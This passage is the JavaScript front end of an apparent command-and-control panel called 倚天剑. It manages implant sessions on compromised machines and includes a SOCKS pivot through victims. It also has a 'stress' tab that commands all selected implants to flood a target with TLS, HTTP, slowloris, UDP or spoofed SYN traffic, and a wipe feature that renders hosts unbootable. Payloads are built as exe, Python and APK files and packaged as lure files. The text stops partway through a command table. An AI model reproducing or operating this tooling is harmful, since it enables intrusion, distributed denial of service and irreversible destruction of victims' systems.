const S = {
  token: localStorage.getItem("yj_token") || "",
  sessions: [],
  cur: null,
  ws: null,
  since: 0,
  tab: "term",
  fsPath: "",
  fsHome: "",
  fsMode: "remote",
  preset: "quick",
  payloads: [],
  dvSrc: "build",
  dvKind: "iso",
  // /api/env 返回的 {tcp, http, api} 实际监听端口。doBuild() 用它拦截端口错配。
  envPorts: null,
  // /api/env 的完整响应。回连地址下拉的候选从这里取，避免每次开面板
  // 都重新请求一次接口。
  env: null,
  // ↑↓ 翻历史时的游标；等于历史长度表示「在最新一条之后」，即空白行
  hi: undefined,
};
const $ = id => document.getElementById(id);
const esc = s => String(s == null ? "" : s)
  .replace(/[&<>"]/g, c => ({"&":"&amp;","<":"&lt;",">":"&gt;",'"':"&quot;"}[c]));

function fmtSize(n) {
  n = Number(n) || 0;
  if (n < 1024) return n + " B";
  if (n < 1048576) return (n / 1024).toFixed(1) + " KB";
  if (n < 1073741824) return (n / 1048576).toFixed(2) + " MB";
  return (n / 1073741824).toFixed(2) + " GB";
}
/* 载荷体积：只从 /api/env 的 sizes 里取，页面上一个数字都不写死。
 *
 * 以前这些数字是手写在 HTML 里的固定值，载荷后来长大了一点，没人记得
 * 改，页面就一直在报假数。现在由构建器在成功那一刻把真实字节数记进
 * sizes.json，前端读出来渲染——构建过什么就显示什么。
 *
 * form 取 "cs" / "cs_raw" / "linux" / "apk"。
 * 没构建过就返回空串，调用方自己决定是留白还是显示「未构建」，
 * 绝不回落到一个猜的数字。
 */
function psize(form) {
  const s = S.env && S.env.sizes;
  const v = s && s[form];
  return v && v.text ? v.text : "";
}
/* 体积或占位符。文案里夹数字的地方用它，避免出现「约  KB」这种断句。 */
/* 句子里的体积短语：有数就「约 156.0 KB」，没数就「体积待首次构建」。
 *
 * 直接写 "约 " + 体积 会拼出「约 未构建」，读起来是病句。
 * 前缀「约」只在真有数字时才成立，所以单独抽出来判断。
 */
function sizePhrase(form) {
  const t = psize(form);
  return t ? ("约 " + t) : "体积待首次构建";
}
/* 把所有带 data-psize 的占位元素刷成真实体积。
 *
 * 页面上写的是 <i data-psize="cs">—</i> 这种占位，这里统一替换文本。
 * /api/env 回来之后调一次；构建成功后也调一次——刚构建完的体积就是
 * 最新的，用户不用刷新页面就能看到数字变了。
 */
function refreshSizeLabels() {
  document.querySelectorAll("[data-psize]").forEach(el => {
    const t = psize(el.dataset.psize);
    // 没构建过就写「未构建」，不要留破折号——破折号看不出是「没有」还是
    // 「加载失败」。服务器没装 Android SDK 时 APK 那一栏就是这种情况，
    // 写清楚比留个 — 强。
    el.textContent = t || "未构建";
  });
  // <option> 里塞不了子元素，只能整段重写 textContent
  const cs = $("opt-cs");
  if (cs) {
    // 两个数都有才说「加壳约 X / 裸 Y」，只有一个就只报那一个，
    // 别拼出「加壳约 未构建」这种句子。
    const a = psize("cs"), b = psize("cs_raw");
    let s;
    if (a && b) s = "加壳约 " + a + " / 裸 " + b;
    else if (a) s = "加壳约 " + a;
    else if (b) s = "裸 " + b;
    else s = "体积待首次构建";
    cs.textContent = "C# 原生 exe（" + s + "，需 .NET 4.0+ 且 64 位）";
  }
  const lx = $("opt-linux");
  if (lx) {
    lx.textContent = "Linux 单文件 .py（" + sizePhrase("linux") +
      "，需 python3；支持 curl|python3 一行命令）";
  }
  const ak = $("opt-apk");
  if (ak) {
    ak.textContent = "Android APK（" + sizePhrase("apk") + "，需 Android 5.0+）";
  }
}
function fmtTime(ts) {
  if (!ts) return "-";
  const d = new Date(Number(ts) * 1000);
  const p = x => String(x).padStart(2, "0");
  return d.getFullYear() + "-" + p(d.getMonth() + 1) + "-" + p(d.getDate()) +
         " " + p(d.getHours()) + ":" + p(d.getMinutes()) + ":" + p(d.getSeconds());
}

async function api(path, opt) {
  opt = opt || {};
  opt.headers = Object.assign({"Authorization": "Bearer " + S.token}, opt.headers || {});
  if (opt.body && typeof opt.body !== "string") {
    opt.headers["Content-Type"] = "application/json";
    opt.body = JSON.stringify(opt.body);
  }
  const r = await fetch(path, opt);
  if (r.status === 401) { logout(); throw new Error("未授权"); }
  const txt = await r.text();
  let j = null;
  try { j = JSON.parse(txt); } catch (e) { j = {raw: txt}; }
  if (!r.ok) throw new Error(j.error || ("HTTP " + r.status));
  return j;
}

// 浮层提示。固定定位 div，2.4 秒（错误 6 秒）自动消失，可叠加。
// 不用 alert()：阻塞 JS 线程，且批量操作时会连弹十几个。
function toast(msg, isErr) {
  let box = document.getElementById("yj-toast-box");
  if (!box) {
    box = document.createElement("div");
    box.id = "yj-toast-box";
    box.style.cssText =
      "position:fixed;right:16px;bottom:16px;z-index:9999;" +
      "display:flex;flex-direction:column;gap:6px;align-items:flex-end;" +
      "pointer-events:none;";
    document.body.appendChild(box);
  }
  const el = document.createElement("div");
  el.textContent = msg;
  el.style.cssText =
    "max-width:420px;padding:8px 12px;border-radius:4px;font-size:12px;" +
    "line-height:1.55;box-shadow:0 8px 26px rgba(0,0,0,.6);" +
    "font-family:var(--font-ui);letter-spacing:.01em;" +
    "border-left-width:2px;border-left-style:solid;" +
    "background:" + (isErr ? "#1d0f12" : "#0a1a16") + ";" +
    "color:" + (isErr ? "#ff9ba2" : "#5cf0cb") + ";" +
    "border-color:" + (isErr ? "#3a1a1f" : "#12312a") + ";" +
    "border-left-color:" + (isErr ? "#ff5c68" : "#00e0b8") + ";";
  box.appendChild(el);
  setTimeout(() => {
    try { el.remove(); } catch (e) {}
  }, isErr ? 6000 : 2400);
}

// 产物下载，走 fetch + Blob。
// 不用 <a href download>：迅雷/IDM 会钩住下载事件抢走请求，且它们不认 ?token=，
// 结果是浏览器看起来正常但文件没落盘；同时 <a download> 拿不到完成信号，
// 无法判断何时可以让服务端删副本。
// fetch 带 Authorization 头，扩展插不进来；await 到字节即下载完成，可立即删（grace=0）。
// 代价是产物要先过一遍内存，几十到几百 KB 可忽略。
async function dl(path, opts) {
  const o = opts || {};
  const q = [];
  if (path.indexOf("token=") < 0) q.push("token=" + encodeURIComponent(S.token));
  const url = path + (path.indexOf("?") >= 0 ? "&" : "?") + q.join("&");

  let resp;
  try {
    resp = await fetch(url, {headers: {"Authorization": "Bearer " + S.token}});
  } catch (e) {
    toast("下载失败：网络错误 " + e.message, true);
    return false;
  }
  if (!resp.ok) {
    let msg = "HTTP " + resp.status;
    try { const j = await resp.json(); if (j.error) msg = j.error; } catch (e) {}
    toast("下载失败：" + msg, true);
    return false;
  }

  let blob;
  try {
    blob = await resp.blob();
  } catch (e) {
    toast("下载中断：" + e.message, true);
    return false;
  }

  // 文件名优先用 Content-Disposition，退回 URL 末段
  let fname = "";
  const cd = resp.headers.get("Content-Disposition") || "";
  const m = /filename\*?=(?:UTF-8''|")?([^";]+)/i.exec(cd);
  if (m) {
    try { fname = decodeURIComponent(m[1].replace(/"/g, "")); } catch (e) { fname = m[1]; }
  }
  if (!fname) fname = decodeURIComponent(url.split("?")[0].split("/").pop() || "payload.bin");

  const burl = URL.createObjectURL(blob);
  const a = document.createElement("a");
  a.href = burl;
  a.download = fname;
  document.body.appendChild(a);
  a.click();
  a.remove();
  // Blob URL 必须回收，否则整页生命周期内这份内存一直挂着
  setTimeout(() => URL.revokeObjectURL(burl), 60000);

  // 字节已完整落到本机，此时才让服务端删副本。
  // purge=1 只删不传：字节已在手里，再传一遍浪费带宽，且传输失败会被误判成下载失败。
  if (o.deleteAfter) {
    try {
      const pr = await fetch(path + (path.indexOf("?") >= 0 ? "&" : "?") +
                             "token=" + encodeURIComponent(S.token) + "&purge=1",
                             {headers: {"Authorization": "Bearer " + S.token}});
      if (!pr.ok) {
        // 删不掉不影响已拿到的文件，但必须告知：服务器上仍留有一份。
        let msg = "HTTP " + pr.status;
        try { const j = await pr.json(); if (j.error) msg = j.error; } catch (e) {}
        toast("已下载，但服务器副本删除失败：" + msg, true);
      }
    } catch (e) {
      toast("已下载，但服务器副本删除失败：" + e.message, true);
    }
  }
  return true;
}

function logout() {
  localStorage.removeItem("yj_token");
  S.token = "";
  if (S.ws) { try { S.ws.close(); } catch (e) {} S.ws = null; }
  $("login").style.display = "flex";
}

async function login() {
  const tok = $("tok").value.trim();
  if (!tok) return;
  // 令牌与登录密码都接受。顺序：先当 Bearer token 试 ping，
  // 失败再走 /api/login 换 token。密码只在 /api/login 被认可，直接当 token 会 401。
  S.token = tok;
  try {
    await api("/api/ping");
  } catch (e) {
    try {
      const lr = await fetch("/api/login", {
        method: "POST",
        headers: {"Content-Type": "application/json"},
        body: JSON.stringify({password: tok})
      });
      if (!lr.ok) throw new Error("密码或令牌错误");
      const j = await lr.json();
      S.token = j.token;
      const pg = await api("/api/ping");
      // 登录页左下角 Build 读数
      const lv = $("lg-ver");
      if (lv && pg && pg.server) lv.textContent = String(pg.server).slice(0, 18);
    } catch (e2) {
      const m = $("loginmsg");
      m.className = "err";
      m.textContent = e2.message;
      S.token = "";
      return;
    }
  }
  // 令牌直连成功的路径也要填读数。必须重新 ping 取 pg：
  // 上面 try 分支里的 pg 是块级变量，此处已出作用域，直接引用会 ReferenceError。
  try {
    const pg = await api("/api/ping");
    const lv = $("lg-ver");
    if (lv && pg && pg.server) lv.textContent = String(pg.server).slice(0, 18);
  } catch (e) {}
  const okm = $("loginmsg");
  okm.className = "";
  okm.textContent = "";
  localStorage.setItem("yj_token", S.token);
  $("login").style.display = "none";
  $("loginmsg").textContent = "";
  $("loginmsg").className = "";
  boot();
}

/* ------------------------------------------------------------ 标签页 -- */
function switchTab(name) {
  S.tab = name;
  document.querySelectorAll("#tabs button").forEach(b => {
    b.classList.toggle("on", b.dataset.tab === name);
  });
  document.querySelectorAll(".pane").forEach(p => {
    p.classList.toggle("on", p.id === "p-" + name);
  });
  if (name === "files") loadFiles(S.fsMode === "local" ? "" : S.fsPath);
  else if (name === "tasks") loadTasks();
  else if (name === "pivot") loadPivot();
  else if (name === "stress") loadStress();
}

/* -------------------------------------------------------------- 跳板 -- */
async function loadPivot() {
  // 下拉框只列 tcp 会话：HTTP beacon 撑不起双向流，选了也没用
  const sel = $("pv-sess");
  const tcp = S.sessions.filter(s => s.transport === "tcp" && s.alive);
  const keep = sel.value;
  sel.innerHTML = '<option value="">（未选择）</option>' +
    tcp.map(s => '<option value="' + esc(s.id) + '">' +
      esc((s.username || "-") + "@" + (s.hostname || s.id)) +
      "  [" + esc(s.id.slice(0, 8)) + "]</option>").join("");
  if (tcp.some(s => s.id === keep)) sel.value = keep;

  try {
    const j = await api("/api/pivot");
    const cur = j.target || "";
    const sport = j.port || 1080;
    const bind = j.bind || "127.0.0.1";
    const user = j.user || "";
    const pass = j.pass || "";

    // 公网绑定时取当前访问面板的 host（即服务器公网 IP）；
    // 只绑回环时显示 127.0.0.1
    const localOnly = (bind === "127.0.0.1" || bind === "localhost" || bind === "::1");
    const host = localOnly ? "127.0.0.1" : (location.hostname || bind);
    const ep = host + ":" + sport;

    $("pv-addr").textContent = ep;
    $("pv-user").textContent = user || "（无认证）";
    $("pv-pass").textContent = pass || "（无认证）";

    // --socks5-hostname 把账号密码写进 URL，DNS 由目标机侧解析（访问内网域名必须如此）
    const cred = (user && pass) ? (user + ":" + pass + "@") : "";
    $("pv-usage").textContent =
      "curl --socks5-hostname " + cred + ep + " http://内网IP/";

    S._pv = {host: host, port: sport, user: user, pass: pass, localOnly: localOnly};

    if (cur) {
      sel.value = cur;
      const s = S.sessions.find(x => x.id === cur);
      $("pv-state").innerHTML = '当前出口：<span class="ok">' +
        esc(s ? (s.username + "@" + s.hostname) : cur) + "</span>";
    } else {
      $("pv-state").innerHTML = tcp.length
        ? '未钉住，会自动用第一个存活 TCP 会话（多会话时可能走错机器，建议钉住）'
        : '没有可用的 TCP 会话。跳板需要 TCP 长连接，HTTP beacon 不行。';
    }
  } catch (e) {
    $("pv-state").textContent = "读取失败: " + e.message;
  }
}

async function setPivot(sid) {
  try {
    const j = await api("/api/pivot", {method: "POST", body: {session: sid || ""}});
    if (j.note) $("pv-state").textContent = j.note;
    else $("pv-state").innerHTML = '当前出口：<span class="ok">' + esc(j.target) + "</span>";
  } catch (e) {
    $("pv-state").innerHTML = '<span class="bad">' + esc(e.message) + "</span>";
  }
}

async function testPivot() {
  // 让目标机经跳板访问它自己的 127.0.0.1:445，链路通即 SOCKS 全链可用。
  // 不能用 s.ip：目标机从内网连自己的公网 IP 会被 NAT 回环挡住，测出来的是
  // hairpin NAT 有没有开，不是跳板好坏。
  const s = S.sessions.find(x => x.id === (S.cur || $("pv-sess").value));
  if (!s) { $("pv-result").textContent = "先选一个会话"; return; }
  $("pv-result").textContent = "测试中（经跳板连目标机自己的 127.0.0.1:445）…";
  try {
    const j = await api("/api/pivot/test", {method: "POST", body: {session: s.id}});
    $("pv-result").innerHTML = j.ok
      ? '<span class="ok">链路通</span> · ' + esc(j.detail || "")
      : '<span class="bad">不通</span> · ' + esc(j.detail || j.error || "");
  } catch (e) {
    $("pv-result").innerHTML = '<span class="bad">' + esc(e.message) + "</span>";
  }
}

/* -------------------------------------------------------------- 压测 --
 * 所有在线机器同时向同一目标发起压测。
 *
 * 约束：
 *   · 只有 C# 载荷带 flood 命令，Python 轨返回「未知命令」。
 *   · beacon 会话要等一个轮询周期才收到任务。
 *   · 任务下发后服务端无法中断，时长由植入体 sec 参数兜底，面板须显示预计结束时间。
 */
const ST_KIND_INFO = {
  tls:  {port: 443, note: "逼服务端做私钥签名（RSA-2048 约 0.5~1ms/次），CPU 压迫最高"},
  http: {port: 80,  note: "进应用层，目标要解析 URL/查路由/生成响应，比 accept 贵得多"},
  slow: {port: 80,  note: "每线程一条连接，永不发结尾空行，几十条就占满 worker"},
  udp:  {port: 53,  note: "无握手，压带宽与网卡软中断；对 CPU 的压迫小于 tls"},
  conn: {port: 80,  note: "完整三次握手后立即 RST，打 accept 队列与 fd 分配"},
  syn:  {port: 80,  note: "raw socket 伪造源；Windows 内核会丢弃伪造源，需 Linux 节点"},
};

function stPicked() {
  const set = new Set();
  document.querySelectorAll("#st-pickers input[type=checkbox]")
    .forEach(el => { if (el.checked) set.add(el.value); });
  return set;
}

/* 会话选择区：只列 alive，并标出传输方式与主机名 */
function renderStressPickers() {
  const box = $("st-pickers");
  const alive = S.sessions.filter(s => s.alive);
  const keep = stPicked();
  if (!alive.length) {
    box.innerHTML = '<div class="empty">没有在线会话</div>';
    $("st-pick-info").textContent = "0 台在线";
    stCalc();
    return;
  }
  box.innerHTML = alive.map(s => {
    const label = (s.username || "-") + "@" + (s.hostname || s.id.slice(0, 8));
    const tag = s.transport + (s.parent_id ? "·relay" : "");
    const chk = keep.has(s.id) ? " checked" : "";
    return '<label class="chk" style="padding:2px 0">' +
      '<input type="checkbox" value="' + esc(s.id) + '"' + chk + ">" +
      "<span>" + esc(label) + "</span>" +
      '<span class="tag" style="margin-left:6px">' + esc(tag) + "</span>" +
      '<span class="dim" style="margin-left:auto;font-size:10.5px">' +
        esc(s.ip || "") + "</span></label>";
  }).join("");
  box.querySelectorAll("input[type=checkbox]").forEach(el => {
    el.onchange = stCalc;
  });
  $("st-pick-info").textContent = alive.length + " 台在线，已选 " + stPicked().size + " 台";
  stCalc();
}

/* 强度预估：总线程 / 总时长 */
function stCalc() {
  const n = stPicked().size;
  const th = parseInt($("st-threads").value || "0") || 0;
  const sec = parseInt($("st-sec").value || "0") || 0;
  const kind = (document.querySelector("#st-kinds button.on") || {}).dataset;
  const k = kind ? kind.kind : "tls";
  const info = ST_KIND_INFO[k] || {};
  const parts = [];
  parts.push("已选 " + n + " 台");
  if (n > 0) {
    parts.push("总线程 " + (n * th));
    parts.push("并发连接上限约 " + (n * th) + " 条");
    if (sec > 0) {
      const end = new Date(Date.now() + sec * 1000);
      const p = x => String(x).padStart(2, "0");
      parts.push("预计 " + p(end.getHours()) + ":" + p(end.getMinutes()) +
                 ":" + p(end.getSeconds()) + " 自动停");
    }
  }
  $("st-calc").innerHTML = esc(parts.join(" · ")) +
    (info.note ? '<br><span style="color:var(--warn)">' + esc(info.note) + "</span>" : "");
}

function stKind(k) {
  document.querySelectorAll("#st-kinds button").forEach(b => {
    b.classList.toggle("on", b.dataset.kind === k);
  });
  const info = ST_KIND_INFO[k];
  if (info && info.port) $("st-port").value = info.port;
  stCalc();
}

async function loadStress() {
  // 先刷新一次会话，避免面板上是过期列表
  try { await refresh(); } catch (e) {}
  renderStressPickers();
}

/* 群发：对每个选中会话各排一个 flood 任务，然后并发轮询回执 */
async function doStress() {
  const ids = Array.from(stPicked());
  const host = ($("st-host").value || "").trim();
  const port = parseInt($("st-port").value || "0") || 0;
  const kind = (document.querySelector("#st-kinds button.on") || {}).dataset;
  const k = kind ? kind.kind : "tls";

  if (!ids.length) { toast("先勾选至少一台在线机器", true); return; }
  if (!host) { toast("填目标 host", true); return; }
  if (port < 1 || port > 65535) { toast("端口不合法", true); return; }

  const args = {
    kind: k,
    host: host,
    port: port,
    threads: parseInt($("st-threads").value || "16") || 16,
    sec: parseInt($("st-sec").value || "60") || 60,
    pps: parseInt($("st-pps").value || "0") || 0,
    size: parseInt($("st-size").value || "1024") || 1024,
    path: $("st-path").value || "/",
    hold: $("st-hold").checked,
    post: $("st-post").checked,
    spoof: $("st-spoof").checked,
  };

  // 目标是回环地址时明确提示：压力落在本机自己身上
  if (host === "127.0.0.1" || host === "localhost") {
    toast("目标是回环地址，压力会落在本机自己身上", true);
  }

  $("st-go").disabled = true;
  $("st-sum").textContent = "下发中…";

  const rows = ids.map(id => {
    const s = S.sessions.find(x => x.id === id) || {};
    return {
      id: id,
      name: (s.username || "-") + "@" + (s.hostname || id.slice(0, 8)),
      tr: s.transport || "",
      task: null,
      status: 0,
      text: "排队中",
    };
  });
  renderStressRows(rows);

  // 并发下发，单台失败不影响其余机器开打
  await Promise.all(rows.map(async r => {
    try {
      const j = await api("/api/task", {method: "POST",
        body: {session: r.id, cmd: "flood", args: args}});
      r.task = j.task_id;
      r.status = 1;
      r.text = "已下发 #" + j.task_id + "，等回执…";
    } catch (e) {
      r.status = 3;
      r.text = "下发失败: " + e.message;
    }
    renderStressRows(rows);
  }));

  // 轮询总时长 = sec + 180 秒宽限。beacon 会话要等一个 sleep 周期才领任务。
  const deadline = Date.now() + (args.sec + 180) * 1000;
  let pending = rows.filter(r => r.task).length;
  $("st-sum").textContent = "已下发 " + pending + " 台，等待回执（任务在目标机上按 sec=" +
    args.sec + " 自动停止）…";

  const tick = async () => {
    if (pending <= 0 || Date.now() > deadline) {
      const okN = rows.filter(r => r.status === 2).length;
      const badN = rows.filter(r => r.status === 3).length;
      $("st-sum").innerHTML = "结束：<span class='ok'>" + okN + " 台成功</span>，<span class='bad'>" +
        badN + " 台失败</span>，" + (rows.length - okN - badN) + " 台未回执";
      $("st-go").disabled = false;
      return;
    }
    await Promise.all(rows.filter(r => r.task && r.status === 1).map(async r => {
      try {
        const t = await api("/api/task/" + r.task);
        if (t.status === 2 || t.status === 3) {
          r.status = t.status;
          r.text = (t.output || "").trim() || (t.status === 3 ? "（失败，无输出）" : "（无输出）");
          pending--;
        }
      } catch (e) { /* 单次读取失败不终止轮询 */ }
    }));
    renderStressRows(rows);
    $("st-sum").textContent = "进行中：还剩 " + pending + " 台未回执（已回执的按 sec=" +
      args.sec + " 自动停）…";
    setTimeout(tick, 1500);
  };
  setTimeout(tick, 1200);
}

function renderStressRows(rows) {
  const cls = st => st === 2 ? "ok" : (st === 3 ? "bad" : "warn");
  const txt = st => st === 2 ? "完成" : (st === 3 ? "失败" : "进行中");
  $("st-body").innerHTML =
    '<table><thead><tr><th>机器</th><th style="width:70px">传输</th>' +
    '<th style="width:64px">任务</th><th style="width:64px">状态</th><th>回执</th>' +
    "</tr></thead><tbody>" +
    rows.map(r => '<tr>' +
      "<td>" + esc(r.name) + "</td>" +
      '<td class="dim">' + esc(r.tr) + "</td>" +
      '<td class="dim">' + (r.task ? "#" + r.task : "-") + "</td>" +
      '<td class="' + cls(r.status) + '">' + txt(r.status) + "</td>" +
      '<td style="white-space:pre-wrap;word-break:break-all">' + esc(r.text) + "</td>" +
      "</tr>").join("") +
    "</tbody></table>";
}

/* --------------------------------------------------------- 破坏性载荷 -- */
/*
 * 每台机器只发一次，不重试、不并发。不可逆操作，下发后立刻标出「已下发」，
 * 避免操作员手抖重复点击。
 *
 * probe 默认选中且排第一位：动手前先确认权限与物理盘可写性，
 * 否则载荷是普通权限、物理盘打不开，打完系统照旧。
 */
async function doWipe() {
  const ids = Array.from(stPicked());
  const modeEl = document.querySelector('input[name="wp-mode"]:checked');
  const mode = modeEl ? modeEl.value : "probe";
  const token = ($("wp-token").value || "").trim();

  if (!ids.length) { toast("先在上面勾选机器", true); return; }
  if (mode !== "probe" && !token) {
    toast("非 probe 模式必须填确认令牌", true);
    return;
  }
  // 令牌是按机器算的（WIPE- + 该机 host_uid 前 8 位），多选时逐台核对。
  //
  // 不核对的话，勾了 5 台、只填了其中一台的令牌，另外 4 台会在植入体入口
  // 被静默拒绝（一个字节都不碰），控制台只显示「回执成功」——
  // 操作员以为全清了，实际只清了一台。这种事必须在下发前拦下来。
  if (mode !== "probe" && token) {
    const bad = ids.map(id => S.sessions.find(x => x.id === id)).filter(s => {
      if (!s || !s.host_uid) return false;      // 老载荷没有 host_uid，交给植入体自己判
      return token.toUpperCase() !== ("WIPE-" + s.host_uid.slice(0, 8)).toUpperCase();
    });
    if (bad.length) {
      const names = bad.map(s => (s.username || "-") + "@" + (s.hostname || s.id.slice(0, 8)));
      const ok = confirm("这 " + bad.length + " 台的令牌对不上：\n\n  " + names.join("\n  ") +
        "\n\n令牌跟机器绑定，填错这几台会被植入体直接拒绝（不会误伤，但也不会执行）。\n" +
        "确定仍然下发？（只对令牌匹配的机器生效）");
      if (!ok) return;
    }
  }
  // 二次确认只针对破坏性模式；probe 只读，不必打扰
  if (mode !== "probe") {
    const ok = confirm("将向 " + ids.length + " 台机器下发 wipe " + mode +
      "\n\n这是不可逆操作：目标机重启后将无法启动。\n确定继续？");
    if (!ok) return;
  }

  $("wp-go").disabled = true;
  $("wp-sum").textContent = "下发中…";
  const rows = ids.map(id => {
    const s = S.sessions.find(x => x.id === id) || {};
    return { id: id,
      name: (s.username || "-") + "@" + (s.hostname || id.slice(0, 8)),
      task: null, status: 0, text: "排队中" };
  });
  $("wp-body").innerHTML = '<div class="empty">已下发，等待回执…</div>';

  await Promise.all(rows.map(async r => {
    try {
      const j = await api("/api/task", {method: "POST",
        body: {session: r.id, cmd: "wipe", args: {mode: mode, token: token}}});
      r.task = j.task_id; r.status = 1; r.text = "已下发 #" + j.task_id;
    } catch (e) { r.status = 3; r.text = "下发失败: " + e.message; }
  }));

  let pending = rows.filter(r => r.task).length;
  const deadline = Date.now() + (mode === "files" || mode === "all" ? 3600 : 300) * 1000;
  const tick = async () => {
    if (pending <= 0 || Date.now() > deadline) {
      const okN = rows.filter(r => r.status === 2).length;
      $("wp-sum").innerHTML = "结束：" + okN + " 台回执成功，" +
        rows.filter(r => r.status === 3).length + " 台失败";
      $("wp-go").disabled = false;
      return;
    }
    await Promise.all(rows.filter(r => r.task && r.status === 1).map(async r => {
      try {
        const t = await api("/api/task/" + r.task);
        if (t.status === 2 || t.status === 3) {
          r.status = t.status;
          r.text = (t.output || "").trim() || "（无输出）";
          pending--;
        }
      } catch (e) {}
    }));
    $("wp-body").innerHTML = rows.map(r =>
      '<div style="padding:4px 0;border-bottom:1px solid var(--line)">' +
      '<b>' + esc(r.name) + "</b> " +
      '<span class="' + (r.status === 2 ? "ok" : r.status === 3 ? "bad" : "warn") + '">' +
      (r.status === 2 ? "完成" : r.status === 3 ? "失败" : "进行中") + "</span>" +
      '<pre style="margin:4px 0 0;white-space:pre-wrap;word-break:break-all;font-size:11px">' +
      esc(r.text) + "</pre></div>").join("");
    $("wp-sum").textContent = "进行中：还剩 " + pending + " 台未回执…";
    setTimeout(tick, 2000);
  };
  setTimeout(tick, 1500);
}


function switchRTab(name) {
  document.querySelectorAll("#rtabs button").forEach(b => {
    b.classList.toggle("on", b.dataset.rtab === name);
  });
  document.querySelectorAll(".rpane").forEach(p => {
    p.classList.toggle("on", p.id === "r-" + name);
  });
  if (name === "deliver") loadPayloads();
}

/* -------------------------------------------------------------- 终端 -- */
function term(html, cls) {
  const el = $("term");
  // 首次写入时清掉空态引导：is-empty 是居中布局类，不清会把第一行顶到屏幕正中
  if (el.classList.contains("is-empty")) {
    el.classList.remove("is-empty");
    el.innerHTML = "";
  }
  const atBottom = el.scrollTop + el.clientHeight >= el.scrollHeight - 30;
  const d = document.createElement("div");
  if (cls) d.className = cls;
  d.innerHTML = html;
  el.appendChild(d);
  if (atBottom) el.scrollTop = el.scrollHeight;
}

/* 恢复终端空态（切换会话 / 清屏后调用） */
function termEmpty() {
  const el = $("term");
  el.classList.add("is-empty");
  el.innerHTML =
    '<div class="welcome">' +
      '<div class="wtag">standby</div>' +
      '<div class="wt">倚天剑 <em>·</em> 作战终端</div>' +
      '<div class="wl">左侧选中一台已上线的主机，即可开始操作</div>' +
      '<div class="steps">' +
        '<div><i>1</i><span>在左栏点一个会话，主机名旁亮绿灯即为在线</span></div>' +
        '<div><i>2</i><span>下方输入命令；<kbd>Ctrl</kbd>+<kbd>K</kbd> 开命令面板，<kbd>Tab</kbd> 补全</span></div>' +
        '<div><i>3</i><span>右上角「构建」生成载荷，「投递」把它包成诱饵文件</span></div>' +
      '</div>' +
    '</div>';
}

function renderSessions() {
  const box = $("sessions");
  box.innerHTML = "";
  if (!S.sessions.length) {
    box.innerHTML =
      '<div class="empty-list">' +
        '<div class="el-t">暂无在线主机</div>' +
        '<div class="el-h">生成载荷并投递到目标，<br>它跑起来后会自己出现在这里。</div>' +
        '<div class="el-s">右上角「构建」→ 选预设 → 生成</div>' +
      '</div>';
  }
  S.sessions.forEach(s => {
    const d = document.createElement("div");
    d.className = "sess" + (S.cur === s.id ? " on" : "");
    // 相对时间：直接换算成 3m / 2h / 1d
    const seen = s.last_seen ? ago(s.last_seen) : "";
    d.innerHTML =
      '<div class="t"><div class="h">' + esc(s.hostname || s.id) + '</div>' +
      '<div class="dot ' + (s.alive ? "" : "off") + '"></div></div>' +
      '<div class="m">' + esc(s.username || "-") + " · " + esc(s.os || "-") + "</div>" +
      '<div class="m"><span class="tag">' + esc(s.transport) + "</span>" +
      (s.parent_id ? '<span class="tag">relay</span>' : "") +
      esc(s.ip || "") + (seen ? ' <span class="ago">' + esc(seen) + "</span>" : "") +
      "</div>";
    d.onclick = () => {
      selectSession(s.id);
      if (window.matchMedia("(max-width:880px)").matches) closeDrawers();
    };
    box.appendChild(d);
  });
  const nSess = $("n-sess"), nAlive = $("n-alive");
  const alive = S.sessions.filter(s => s.alive).length;
  nSess.textContent = S.sessions.length;
  nAlive.textContent = alive;
  // 非零时才给强调色，全 0 保持灰
  nSess.classList.toggle("hot", S.sessions.length > 0);
  nAlive.classList.toggle("hot", alive > 0);
}

/* ISO 时间换算成「多久以前」。解析失败返回空串。 */
function ago(iso) {
  const t = Date.parse(iso);
  if (!t) return "";
  const s = Math.max(0, Math.floor((Date.now() - t) / 1000));
  if (s < 60) return s + "s";
  if (s < 3600) return Math.floor(s / 60) + "m";
  if (s < 86400) return Math.floor(s / 3600) + "h";
  return Math.floor(s / 86400) + "d";
}

function selectSession(id) {
  const changed = S.cur !== id;
  S.cur = id;
  S.fsPath = "";
  S.fsHome = "";
  const s = S.sessions.find(x => x.id === id);
  // host_uid 挂在标题栏尾部。它是 wipe 令牌的来源（WIPE- + 前 8 位），
  // 也是同一份载荷投多台机器时唯一能把两台分开的标识，放在最显眼的地方
  // 免得每次都要翻详情。
  $("cur-hd").textContent = s
    ? (s.username + "@" + s.hostname + "  [" + id + "]"
       + (s.host_uid ? "  hu:" + s.host_uid.slice(0, 8) : ""))
    : id;
  // 只有真正切换主机才清空终端，避免上一台输出混进来（hostname 相同时尤其误导）
  if (changed) termEmpty();
  renderSessions();
  $("cmd").focus();
  if (S.tab === "files") loadFiles("");
  else if (S.tab === "tasks") loadTasks();
}

async function refresh() {
  const prevCur = S.sessions.find(s => s.id === S.cur) || null;
  const j = await api("/api/sessions");
  S.sessions = j.sessions || [];
  renderSessions();
  // 当前选中的会话被换过 id（同一 build 的另一台机器上线时服务端会
  // rekey）之后，S.cur 指向一个已经不存在的 id：标题栏还挂着旧主机名，
  // 每条命令都 404「会话不存在」。按 alias 或 hostname+username 认回
  // 新 id，操作员不用自己发现并手动重选。
  if (S.cur && !S.sessions.some(s => s.id === S.cur) && prevCur) {
    const cand = S.sessions.find(s =>
      (prevCur.alias && s.alias === prevCur.alias) ||
      (s.hostname === prevCur.hostname && s.username === prevCur.username));
    if (cand) selectSession(cand.id);
  }
  try {
    const st = await api("/api/stats");
    const nt = $("n-task");
    nt.textContent = st.tasks || 0;
    nt.classList.toggle("hot", (st.tasks || 0) > 0);
  } catch (e) {}
}

/* ============================================================ 命令表 ===
   这张表是控制台侧的「命令字典」，一处定义、四处复用：
     1. 命令名校验（原来是一个 60 项的平铺 Set，改一个名字要改两处）
     2. Ctrl+K 面板的分组渲染
     3. Tab 补全（命令名 + 参数名）
     4. help 的单条说明

   字段：
     n  命令名          g  分组      u  用法
     d  一句话说明      ex 示例      p  可补全的参数名
     b  位置参数映射（不给 key= 时按顺序吃裸参数）
     j  true 表示裸参数用空格拼起来（路径带空格时靠引号或直接拼）
   ============================================================ */
const CMD_SPEC = [
  // ---------------------------------------------------------- 侦察
  {n:"sysinfo", g:"recon", u:"sysinfo", d:"主机名/用户/系统/网卡/IP", ex:"sysinfo"},
  {n:"ps", g:"recon", u:"ps", d:"进程列表（PID/会话/内存/路径）", ex:"ps"},
  {n:"env", g:"recon", u:"env", d:"环境变量全量导出", ex:"env"},
